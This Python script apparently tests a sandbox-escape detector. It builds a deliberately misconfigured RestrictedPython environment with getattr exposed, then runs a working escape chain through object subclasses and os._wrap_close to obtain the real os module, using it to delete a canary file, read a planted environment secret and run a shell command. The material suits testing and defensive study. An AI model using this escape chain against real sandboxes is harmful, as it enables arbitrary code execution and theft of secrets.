
import os
import sys
import tempfile

from RestrictedPython import compile_restricted, safe_globals
from RestrictedPython.Guards import safer_getattr
from RestrictedPython.PrintCollector import PrintCollector
from RestrictedPython.Eval import default_guarded_getiter, default_guarded_getitem


def misconfigured_globals(extra=None):
    g = dict(safe_globals)
    g["_getattr_"] = safer_getattr
    g["_getiter_"] = default_guarded_getiter
    g["_getitem_"] = default_guarded_getitem
    g["_print_"] = PrintCollector
    g["getattr"] = getattr          # <-- THE misconfiguration
    if extra:
        g.update(extra)
    return g


def step(label, code, extra=None, truncate=None):
    """Run one expression in the weak sandbox and print its value."""
    g = misconfigured_globals(extra)
    bc = compile_restricted(f"result = (\n{code}\n)", "<step>", "exec")
    exec(bc, g)
    val = g.get("result")
    shown = repr(val)
    if truncate and len(shown) > truncate:
        shown = shown[:truncate] + f" ... <truncated, total len {len(shown)}>"
    print(f"   {label}")
    print(f"      code   : {code}")
    print(f"      result : {shown}")
    return val


def prober_verdict(canary_changed=False, marker_leaked=False, forbidden=None):
    forbidden = forbidden or []
    escaped = canary_changed or marker_leaked or bool(forbidden)
    print("   --- DYNAMIC PROBER VERDICT ---")
    print(f"       canary signal fired?      {canary_changed}")
    print(f"       marker-leak signal fired? {marker_leaked}")
    print(f"       forbidden-module fired?   {bool(forbidden)}"
          + (f"  {forbidden}" if forbidden else ""))
    print(f"       oracle escaped = (canary OR marker OR forbidden) = {escaped}")


# reusable full-pivot expression, built once
FIND_WRAP = (
    "[c for c in getattr(getattr(getattr((), '__class__'), '__bases__')[0], "
    "'__subclasses__')() if 'wrap_close' in str(c)][0]"
)
GET_OS = (
    f"getattr(getattr({FIND_WRAP}, '__init__'), '__globals__')"
    f"['sys'].modules['os']"
)



work = tempfile.mkdtemp(prefix="escape_trace_")
print("Working directory (REAL, on disk):")
print(f"    {work}\n")
print("Powered by ONE misconfiguration: exposed getattr.")
print("Correctly-configured RestrictedPython 8.5 blocks all of this.\n")



print("PHASE 1: BUILD THE PIVOT, ONE STEP AT A TIME")
print("         (each step shows the actual intermediate value)")

step("Step 1 -- ask an empty tuple for its type",
     "getattr((), '__class__')")
step("Step 2 -- ask that type for its parent classes",
     "getattr(getattr((), '__class__'), '__bases__')")
step("Step 3 -- take the first parent (this is `object`)",
     "getattr(getattr((), '__class__'), '__bases__')[0]")
allsubs = step("Step 4 -- ask object to list EVERY loaded class",
               "getattr(getattr(getattr((), '__class__'), '__bases__')[0], "
               "'__subclasses__')()",
               truncate=90)
print(f"      (that list has {len(allsubs)} classes loaded in this process)")
step("Step 5 -- search the list for os._wrap_close",
     FIND_WRAP)
step("Step 6 -- get os._wrap_close's __init__ method",
     f"getattr({FIND_WRAP}, '__init__')")

step("Step 7 -- read that __init__'s __globals__ (the os.py namespace)",
     f"getattr(getattr({FIND_WRAP}, '__init__'), '__globals__')",
     truncate=90)
step("Step 8 -- pull 'sys' from it, then sys.modules['os'] (the REAL os)",
     GET_OS)
print("\n   >>> PIVOT COMPLETE: sandboxed code now holds the real, unrestricted os module.\n")


print("PHASE 2: TRIGGER EACH ORACLE SIGNAL WITH A REAL EFFECT")


# --- Signal 1: canary file deletion ---
print("SIGNAL 1: canary file deletion  (os.remove)")
canary = os.path.join(work, "canary.txt")
with open(canary, "w") as f:
    f.write("untouched")
print(f"   canary path : {canary}")
print(f"   BEFORE      : exists={os.path.exists(canary)}, contents={open(canary).read()!r}")
g = misconfigured_globals({"CANARY": canary})
exec(compile_restricted(f"result = getattr({GET_OS}, 'remove')(CANARY)", "<p>", "exec"), g)
changed = not os.path.exists(canary)
print(f"   AFTER       : exists={os.path.exists(canary)}")
prober_verdict(canary_changed=changed)


# --- Signal 2: marker leak ---
print("SIGNAL 2: secret marker leak  (os.environ)")
secret = "TOP_SECRET_" + os.urandom(4).hex()
os.environ["TRACE_SECRET"] = secret
print(f"   planted secret : {secret}")
g = misconfigured_globals()
exec(compile_restricted(
    f"result = getattr(getattr({GET_OS}, 'environ'), 'get')('TRACE_SECRET')",
    "<p>", "exec"), g)
leaked = g.get("result")
print(f"   value read back: {leaked}")
print(f"   exact match    : {leaked == secret}")
prober_verdict(marker_leaked=(leaked == secret))


# --- Signal 3: forbidden module ---
print("SIGNAL 3: forbidden module touched  (os.popen -> subprocess)")
before = set(sys.modules.keys())
print(f"   subprocess loaded before? {'subprocess' in before}")
cmd = "whoami" if os.name != "nt" else "echo %USERNAME%"
g = misconfigured_globals()
exec(compile_restricted(
    f"result = getattr(getattr({GET_OS}, 'popen')({cmd!r}), 'read')()",
    "<p>", "exec"), g)
out = g.get("result")
after = set(sys.modules.keys())
newly = sorted(after - before)
forbidden = {"os", "subprocess", "sys", "importlib", "socket", "shutil"}
hit = sorted(set(newly) & forbidden)
print(f"   real shell output       : {out.strip()!r}")
print(f"   newly-loaded FORBIDDEN   : {hit}")
prober_verdict(forbidden=hit)



print("SUMMARY")
print("PHASE 1 exposed every intermediate value of the pivot:")
print("     () -> class -> object -> all subclasses -> os._wrap_close")
print("     -> __globals__ -> sys.modules['os']")
print("  PHASE 2 used that real os module to trip all three oracle signals,")
print("     and the dynamic prober's verdict was `escaped = True` each time.")
print()
print("  ALL of it required ONE misconfiguration (exposed getattr).")
print("  stress_battery.py shows correctly-configured 8.5 blocks every one.")


os.environ.pop("TRACE_SECRET", None)
print(f"\n(Files kept for inspection at: {work})")
